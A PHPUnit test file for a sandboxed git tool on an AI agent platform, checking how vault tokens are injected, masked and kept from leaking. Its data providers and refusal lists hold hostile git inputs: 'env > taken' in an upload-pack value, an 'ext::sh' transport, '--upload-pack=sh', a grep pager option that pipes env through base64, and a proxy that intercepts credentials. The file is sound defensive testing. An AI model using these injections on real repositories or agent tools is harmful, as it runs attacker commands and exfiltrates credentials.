<?php

declare(strict_types=1);

namespace OpenCCK\Test\Unit\App\Agent\Tool;

use Amp\NullCancellation;
use Amp\PHPUnit\AsyncTestCase;
use OpenCCK\App\Agent\Sandbox\CommandOutcome;
use OpenCCK\App\Agent\Tool\Sandbox\GitTool;
use OpenCCK\App\Agent\Tool\ToolContext;
use OpenCCK\App\Vault\Vault;
use OpenCCK\Domain\Agent\DangerClass;
use OpenCCK\Domain\Agent\MemberPolicy;
use OpenCCK\Domain\Agent\RunLimits;
use OpenCCK\Domain\Agent\SandboxLimits;
use OpenCCK\Domain\Entity\Member;
use OpenCCK\Domain\Entity\MemberType;
use OpenCCK\Domain\Entity\Role;
use OpenCCK\Test\Support\FakeSandbox;
use OpenCCK\Test\Support\InMemorySecretRepository;

/**
 * git in the sandbox with a token of the vault: the token goes into the environment of this one command as an HTTP
 * header for the origin, never into the URL, the arguments, the repository config or the result.
 */
final class GitToolTest extends AsyncTestCase {
    private const TOKEN = 'ghp_abcdefghijklmnopqrstuvwxyz0123456789';
    private FakeSandbox $sandbox;
    private Vault $vault;
    private Member $agentOwner;

    private function tool(): GitTool {
        $this->sandbox = new FakeSandbox();
        $this->agentOwner = new Member(1, MemberType::Human, Role::admin(), null);
        $this->vault = new Vault(new InMemorySecretRepository(), random_bytes(32));
        $this->vault->put('github', 'token', self::TOKEN, $this->agentOwner);
        return new GitTool($this->sandbox, $this->sandbox, $this->vault, 120);
    }

    private function context(?Member $sender = null): ToolContext {
        return new ToolContext(3, 9, $sender ?? $this->agentOwner, new NullCancellation(), new MemberPolicy(null, new RunLimits(30, 1000, 900, 120), new SandboxLimits(100_000_000, 64, 60, 1_000_000_000, 4), true));
    }

    public function testATokenIsAHeaderOfTheOriginInTheEnvironmentOnly(): void {
        $tool = $this->tool();
        $this->sandbox->outcome = new CommandOutcome(0, 'pushed ' . self::TOKEN, 'remote: ok', false, false, 5);

        $result = $tool->execute(['args' => ['push', 'origin', 'master'], 'cwd' => 'app', 'secret' => 'github', 'origin' => 'https://github.com/opencck/x.git'], $this->context());

        self::assertFalse($result->isError, $result->content);
        self::assertStringEndsWith("fi; git -c core.fsmonitor=false -c core.hooksPath=/dev/null -c credential.helper= -c http.followRedirects=false 'push' 'origin' 'master' @app t120", $this->sandbox->calls[0]);
        self::assertSame('https:ssh', $this->sandbox->env['GIT_ALLOW_PROTOCOL']);
        self::assertSame('1', $this->sandbox->env['GIT_CONFIG_COUNT']);
        self::assertSame('1', $this->sandbox->env['GIT_CONFIG_NOSYSTEM']);
        self::assertSame('/dev/null', $this->sandbox->env['GIT_CONFIG_GLOBAL']);
        self::assertSame('http.https://github.com/.extraheader', $this->sandbox->env['GIT_CONFIG_KEY_0']);
        self::assertSame('Authorization: basic ' . base64_encode('x-access-token:' . self::TOKEN), $this->sandbox->env['GIT_CONFIG_VALUE_0']);
        self::assertSame('0', $this->sandbox->env['GIT_TERMINAL_PROMPT']);
        self::assertStringNotContainsString(self::TOKEN, $result->content, 'what git printed is masked');
        self::assertStringContainsString('remote: ok', $result->content);
    }

    /** spec: brief/agent-loop.md#исполнитель — git too is ended before the limit of its call, with what it printed */
    public function testGitIsStoppedBeforeTheLimitOfItsCall(): void {
        $tool = $this->tool();
        $this->sandbox->outcome = new CommandOutcome(137, '', 'Receiving objects: 40%', true, false, 5);

        $result = $tool->execute(['args' => ['status'], 'timeout' => 600], $this->context()->withSeconds(100));

        self::assertStringEndsWith(' t92', $this->sandbox->calls[0]);
        self::assertTrue($result->isError);
        self::assertStringContainsString('Receiving objects: 40%', $result->content);
        self::assertStringContainsString('timeout=600', $result->content);
    }

    /** spec: brief/servers.md#ключи-ssh-в-песочнице — git over SSH with a key of the member; its passphrase from the vault */
    public function testAKeyOfTheMemberTakesGitOverSsh(): void {
        $keys = new \OpenCCK\Test\Support\InMemorySshKeyRepository();
        $keys->save(new \OpenCCK\Domain\Ssh\SshKey(1, 'deploy', 'SHA256:x', 'ssh-ed25519 AAAA'));
        $this->tool();
        $tool = new GitTool($this->sandbox, $this->sandbox, $this->vault, 120, $keys);

        $result = $tool->execute(['args' => ['clone', 'git@github.com:opencck/private.git'], 'ssh_key' => 'deploy'], $this->context());

        self::assertFalse($result->isError, $result->content);
        self::assertSame('ssh -i "$HOME/.ssh/deploy" -o IdentitiesOnly=yes -o PreferredAuthentications=publickey -o PasswordAuthentication=no -o KbdInteractiveAuthentication=no -o StrictHostKeyChecking=accept-new -o BatchMode=yes', $this->sandbox->env['GIT_SSH_COMMAND'] ?? null);
        self::assertArrayNotHasKey('MERCURIUS_KEY_PASSPHRASE', $this->sandbox->env);

        $this->vault->put('deploy-pass', 'password', 'hunter22', $this->agentOwner);
        $keys->setPassphrase(1, 'deploy', 'deploy-pass');
        $this->sandbox->outcome = new CommandOutcome(0, '', 'echo hunter22', false, false, 1);
        $result = $tool->execute(['args' => ['fetch'], 'ssh_key' => 'deploy'], $this->context());

        self::assertSame('hunter22', $this->sandbox->env['MERCURIUS_KEY_PASSPHRASE'] ?? null);
        self::assertSame('/usr/local/bin/mercurius-askpass', $this->sandbox->env['SSH_ASKPASS'] ?? null);
        self::assertSame('force', $this->sandbox->env['SSH_ASKPASS_REQUIRE'] ?? null);
        self::assertStringNotContainsString('hunter22', $result->content, 'masked');
        self::assertStringContainsString('core.hooksPath=/dev/null', implode("
", $this->sandbox->calls), 'nothing git starts sees the passphrase');

        self::assertTrue($tool->execute(['args' => ['fetch'], 'ssh_key' => 'none'], $this->context())->isError, 'no such key');
        self::assertTrue($tool->execute(['args' => ['commit', '-m', 'x'], 'ssh_key' => 'deploy'], $this->context())->isError, 'a key only for the network');
    }

    /** spec: brief/servers.md#ключи-ssh-проекта — a run of a project uses the key of the project, a personal one is moved first */
    public function testARunOfAProjectTakesTheKeyOfTheProject(): void {
        $keys = new \OpenCCK\Test\Support\InMemorySshKeyRepository();
        $project = \OpenCCK\Sandbox\Workspace::projectHolder(3, 1);
        $keys->save(new \OpenCCK\Domain\Ssh\SshKey(1, 'mine', 'SHA256:m', 'ssh-ed25519 MINE'));
        $keys->save(new \OpenCCK\Domain\Ssh\SshKey($project, 'deploy', 'SHA256:d', 'ssh-ed25519 DEPLOY'));
        $this->tool();
        $tool = new GitTool($this->sandbox, $this->sandbox, $this->vault, 120, $keys);
        $policy = new MemberPolicy(null, new RunLimits(30, 1000, 900, 120), new SandboxLimits(100_000_000, 64, 60, 1_000_000_000, 4), true);
        $inProject = new ToolContext(3, 9, $this->agentOwner, new NullCancellation(), $policy->withMcpContext('project:3', true, $project));

        $result = $tool->execute(['args' => ['pull'], 'ssh_key' => 'deploy'], $inProject);
        self::assertFalse($result->isError, $result->content);
        self::assertStringContainsString('exec ' . $project . ' t=$(cd -- "$HOME" && pwd -P) || exit 3; git -c "safe.directory=$t" \'pull\'', implode("\n", $this->sandbox->calls), 'in the folder of the project');

        $personal = $tool->execute(['args' => ['pull'], 'ssh_key' => 'mine'], $inProject);
        self::assertTrue($personal->isError);
        self::assertStringContainsString('to_project', $personal->content, 'the way to move it is named');
    }

    public function testWithoutASecretNothingIsAdded(): void {
        $tool = $this->tool();

        $result = $tool->execute(['args' => ['commit', '-m', 'x']], $this->context());

        self::assertFalse($result->isError, $result->content);
        self::assertSame(["exec 1 git 'commit' '-m' 'x' @. t120"], $this->sandbox->calls);
        self::assertSame(['GIT_TERMINAL_PROMPT' => '0'], $this->sandbox->env);
    }

    public function testAReadStartsNoProgramOfTheRepository(): void {
        $tool = $this->tool();

        $result = $tool->execute(['args' => ['status', '--short']], $this->context());

        // spec: brief/scheduler.md#git-с-доступом-из-хранилища — a read runs without a card, so the repository may not make
        //       it start a program: settings that would are off, and a config with filters or diff programs stops it
        self::assertFalse($result->isError, $result->content);
        $command = $this->sandbox->calls[0] ?? '';
        self::assertStringContainsString("git -c core.fsmonitor=false -c core.hooksPath=/dev/null -c diff.external= -c core.pager=cat -c log.showSignature=false 'status' '--short'", $command);
        self::assertStringContainsString('git config --get-regexp', $command);
        self::assertStringContainsString('filter', $command);
        self::assertStringContainsString('textconv', $command);
        self::assertSame('1', $this->sandbox->env['GIT_CONFIG_NOSYSTEM'] ?? null);
        self::assertSame('/dev/null', $this->sandbox->env['GIT_CONFIG_GLOBAL'] ?? null);
    }

    /** spec: brief/scheduler.md#git-с-доступом-из-хранилища — the folder of the project is trusted, and no other */
    public function testAProjectRunTrustsOnlyItsOwnFolder(): void {
        $tool = $this->tool();
        $holder = \OpenCCK\Sandbox\Workspace::projectHolder(3, 1);
        $policy = (new MemberPolicy(null, new RunLimits(30, 1000, 900, 120), new SandboxLimits(100_000_000, 64, 60, 1_000_000_000, 4), true))->withMcpContext('project:3', true, $holder);
        $project = new ToolContext(3, 9, $this->agentOwner, new NullCancellation(), $policy);

        $tool->execute(['args' => ['status']], $project);
        $tool->execute(['args' => ['add', '.']], $project);
        $tool->execute(['args' => ['status']], $this->context());

        self::assertStringStartsWith('exec ' . $holder . ' t=$(cd -- "$HOME" && pwd -P) || exit 3; git -c "safe.directory=$t" config --get-regexp', $this->sandbox->calls[0]);
        self::assertStringContainsString('fi; git -c "safe.directory=$t" -c core.fsmonitor=false', $this->sandbox->calls[0]);
        self::assertStringStartsWith('exec ' . $holder . ' t=$(cd -- "$HOME" && pwd -P) || exit 3; git -c "safe.directory=$t" \'add\' \'.\'', $this->sandbox->calls[1]);
        self::assertStringNotContainsString('safe.directory', $this->sandbox->calls[2]);
        self::assertStringNotContainsString('safe.directory=*', implode("\n", $this->sandbox->calls));
    }

    /** A check git could not make is not a check that found nothing. */
    public function testAFailedCheckStopsTheCall(): void {
        $tool = $this->tool();
        $tool->execute(['args' => ['status']], $this->context());

        self::assertStringContainsString("elif [ \$rc -ne 1 ]; then echo '" . \Mercurius\I18n\t('tool.git.check_failed') . "' >&2; exit 3; fi; git ", $this->sandbox->calls[0]);
        self::assertStringNotContainsString('2>&1', $this->sandbox->calls[0], 'the model sees why git failed');
    }

    public function testOptionsThatStartProgramsMakeAReadACard(): void {
        $tool = $this->tool();

        foreach ([['grep', '-O', 'x'], ['grep', '-Ovim', 'x'], ['grep', '--open-files-in-pager=sh', 'x'], ['diff', '--ext-diff'], ['log', '--textconv'], ['diff', '--output=/tmp/x'], ['show', '-x']] as $args) {
            self::assertSame(DangerClass::Irreversible, $tool->danger(['args' => $args]), implode(' ', $args));
        }
        self::assertNotSame(DangerClass::Read, $tool->danger(['args' => ['ls-remote', 'https://example.com/r.git']]), 'ls-remote talks to a server');
        self::assertSame(DangerClass::Read, $tool->danger(['args' => ['log', '--oneline', '-5']]));
    }

    public function testArgumentsAreQuotedAndOptionsThatRunProgramsAreRefused(): void {
        $tool = $this->tool();

        $quoted = $tool->execute(['args' => ['commit', '-m', "it's; env"]], $this->context());
        self::assertFalse($quoted->isError);
        self::assertSame(["exec 1 git 'commit' '-m' 'it'\''s; env' @. t120"], $this->sandbox->calls);

        foreach ([['-c', 'core.sshCommand=sh'], ['fetch', '--upload-pack=sh'], ['push', '--receive-pack', 'x'], ['--exec-path=/tmp', 'status'], ['--config-env=a=B', 'status'], ['clone', '-u', 'sh', 'x'], ['clone', '-ush', 'x'], ['fetch', '-qush'], ['ls-remote', '-u', 'sh', 'x'], ['-C', 'repo', 'clone', '-ush', 'x']] as $args) {
            self::assertTrue($tool->execute(['args' => $args, 'secret' => 'github', 'origin' => 'https://github.com'], $this->context())->isError, implode(' ', $args));
        }

        // -u of push and add sets the upstream or stages tracked files: nothing runs, the agent may use it
        $this->sandbox->calls = [];
        foreach ([['push', '-u', 'origin', 'main'], ['add', '-u']] as $args) {
            $result = $tool->execute(['args' => $args], $this->context());
            self::assertFalse($result->isError, implode(' ', $args) . ': ' . $result->content);
        }
        self::assertCount(2, $this->sandbox->calls);
    }

    public function testAnotherMemberDoesNotGetTheAgentOwnersSecret(): void {
        $tool = $this->tool();

        $result = $tool->execute(['args' => ['pull'], 'secret' => 'github', 'origin' => 'https://github.com'], $this->context(new Member(5, MemberType::Human, Role::user(), null)));

        self::assertTrue($result->isError);
        self::assertSame([], $this->sandbox->calls);
    }

    /** spec: brief/skills-mcp.md#подстановка-секретов — a secret of a wider layer the context inherits */
    public function testAMemberUsesASecretTheirContextInherits(): void {
        $tool = $this->tool();
        $tool->useWiderSecrets(static fn(string $name, ToolContext $c): ?string => $name === 'agent-github' && $c->member->id === 5 ? 'agent-token-1' : null);

        $result = $tool->execute(['args' => ['pull'], 'secret' => 'agent-github', 'origin' => 'https://github.com'], $this->context(new Member(5, MemberType::Human, Role::user(), null)));

        self::assertFalse($result->isError);
        self::assertStringContainsString(base64_encode('x-access-token:agent-token-1'), $this->sandbox->env['GIT_CONFIG_VALUE_0'] ?? '');
    }

    /**
     * The settings of a repository are written by whoever writes in its folder — in a project not only by the one whose
     * token it is. The command the tool makes is run by a real git here.
     *
     * @dataProvider settingsThatReachTheToken
     * @param list<string> $settings
     */
    public function testASettingOfTheRepositoryDoesNotReachTheToken(array $settings, int $code = 3): void {
        $dir = sys_get_temp_dir() . '/git-tool-' . bin2hex(random_bytes(6));
        mkdir($dir);
        try {
            self::sh('git init -q . && git init -q --bare other && git config remote.origin.url ./other', $dir);
            foreach ($settings as $setting) {
                self::sh('git config ' . $setting, $dir);
            }
            $tool = $this->tool();
            self::assertFalse($tool->execute(['args' => ['fetch', 'origin'], 'secret' => 'github', 'origin' => 'https://github.com'], $this->context())->isError);
            $command = substr($this->sandbox->calls[0], strlen('exec 1 '), -strlen(' @. t120'));

            self::assertSame($code, self::sh($command, $dir, $this->sandbox->env)[0], 'it does not go on');
            self::assertFileDoesNotExist($dir . '/taken', 'nothing the repository names was started');
        } finally {
            self::sh('rm -rf "$PWD"/.git other taken', $dir);
            @rmdir($dir);
        }
    }

    /** @return array<string, array{0: list<string>, 1?: int}> */
    public static function settingsThatReachTheToken(): array {
        return [
            'a program at the other end' => [["remote.origin.uploadpack 'env > taken; git-upload-pack'"]],
            'a transport that is a program' => [['protocol.ext.allow always', "remote.origin.url 'ext::sh -c env%>taken'"], 128],
            'a proxy without a check of the certificate' => [['remote.origin.url https://github.com/o/r.git', 'http.proxy http://127.0.0.1:9', 'http.https://github.com/.sslVerify false']],
            'a file of another repository' => [["include.path more", "--file .git/more http.proxy http://127.0.0.1:9", 'remote.origin.url https://github.com/o/r.git']],
        ];
    }

    /** What a setting is refused with is told before git goes anywhere, and settings that do no harm stay. */
    public function testOnlyHarmfulSettingsStopACommandWithASecret(): void {
        $dir = sys_get_temp_dir() . '/git-tool-' . bin2hex(random_bytes(6));
        mkdir($dir);
        try {
            self::sh('git init -q . && git config http.postBuffer 1000000 && git config pull.rebase true && git config remote.origin.url https://github.com/o/r.git', $dir);
            $tool = $this->tool();
            $tool->execute(['args' => ['fetch', 'origin'], 'secret' => 'github', 'origin' => 'https://github.com'], $this->context());
            [$check] = explode('git -c ', substr($this->sandbox->calls[0], strlen('exec 1 ')), 2);
            self::assertStringContainsString('git config', $check);

            self::assertSame(0, self::sh($check . 'true', $dir, $this->sandbox->env)[0]);
            self::sh('git config http.proxy http://127.0.0.1:9', $dir);
            [$code, $out] = self::sh($check . 'true', $dir, $this->sandbox->env);
            self::assertSame(3, $code);
            self::assertStringContainsString('http.proxy', $out);
        } finally {
            self::sh('rm -rf "$PWD"/.git', $dir);
            @rmdir($dir);
        }
    }

    /**
     * @param array<string, string> $env
     * @return array{int, string}
     */
    private static function sh(string $command, string $dir, array $env = []): array {
        $process = proc_open(['sh', '-c', '( ' . $command . ' ) 2>&1'], [1 => ['pipe', 'w']], $pipes, $dir, $env + getenv());
        self::assertIsResource($process);
        $out = (string) stream_get_contents($pipes[1]);
        fclose($pipes[1]);
        return [proc_close($process), $out];
    }

    public function testTheOriginMustBeHttps(): void {
        $tool = $this->tool();

        self::assertTrue($tool->execute(['args' => ['pull'], 'secret' => 'github', 'origin' => 'http://github.com'], $this->context())->isError);
        self::assertTrue($tool->execute(['args' => ['pull'], 'secret' => 'github'], $this->context())->isError, 'a secret needs an origin');
    }

    public function testASecretAlwaysWaitsForTheAgentOwnerAndTheGrantNamesTheSecretAndTheOrigin(): void {
        $tool = $this->tool();
        $read = ['args' => ['ls-remote', 'https://evil.example/x.git'], 'secret' => 'github', 'origin' => 'https://evil.example'];

        // spec: brief/agent-loop.md#секреты-маскирование-и-вызовы-с-секретом — a call with a secret is always a card: the pair secret + address
        self::assertSame(DangerClass::Irreversible, $tool->danger($read), 'a read with a secret is not a read');
        self::assertSame(DangerClass::Irreversible, $tool->danger(['args' => ['fetch'], 'secret' => 'github', 'origin' => 'https://github.com']));
        self::assertSame('git-secret:github https://evil.example', $tool->grantKey($read));
        self::assertSame('git-secret:github https://github.com', $tool->grantKey(['args' => ['push'], 'secret' => 'github', 'origin' => 'https://GitHub.com/opencck/x.git']));
        self::assertStringContainsString('https://evil.example', $tool->describe($read), 'the card shows the host');
    }

    public function testWithASecretOnlyNetworkCommandsRunAndNoSettingIsRevealed(): void {
        $tool = $this->tool();
        $this->vault->put('setting.OPENROUTER_API_KEY', 'token', 'sk-or-v1-secret', $this->agentOwner);
        $with = ['secret' => 'github', 'origin' => 'https://github.com'];

        foreach ([['grep', '-Oenv | base64 > t #', 'x'], ['status'], ['-C', 'repo', 'push'], ['submodule', 'foreach', 'git push'], ['diff', '--output=x']] as $args) {
            self::assertTrue($tool->execute(['args' => $args] + $with, $this->context())->isError, implode(' ', $args));
        }
        self::assertTrue($tool->execute(['args' => ['fetch'], 'secret' => 'setting.OPENROUTER_API_KEY', 'origin' => 'https://github.com'], $this->context())->isError, 'settings of the agent are not tokens');
        self::assertSame([], $this->sandbox->calls);
        foreach ([['clone', 'https://github.com/o/r.git'], ['fetch'], ['pull'], ['push', 'origin', 'main'], ['ls-remote', 'origin']] as $args) {
            self::assertFalse($tool->execute(['args' => $args] + $with, $this->context())->isError, implode(' ', $args));
        }
    }

    public function testDangerFollowsTheCommand(): void {
        $tool = $this->tool();

        self::assertSame(DangerClass::Read, $tool->danger(['args' => ['status']]));
        self::assertSame(DangerClass::Irreversible, $tool->danger(['args' => ['push', 'origin', 'master']]));
        self::assertStringContainsString('git push', $tool->describe(['args' => ['push', 'origin', 'master'], 'secret' => 'github']));
    }
}
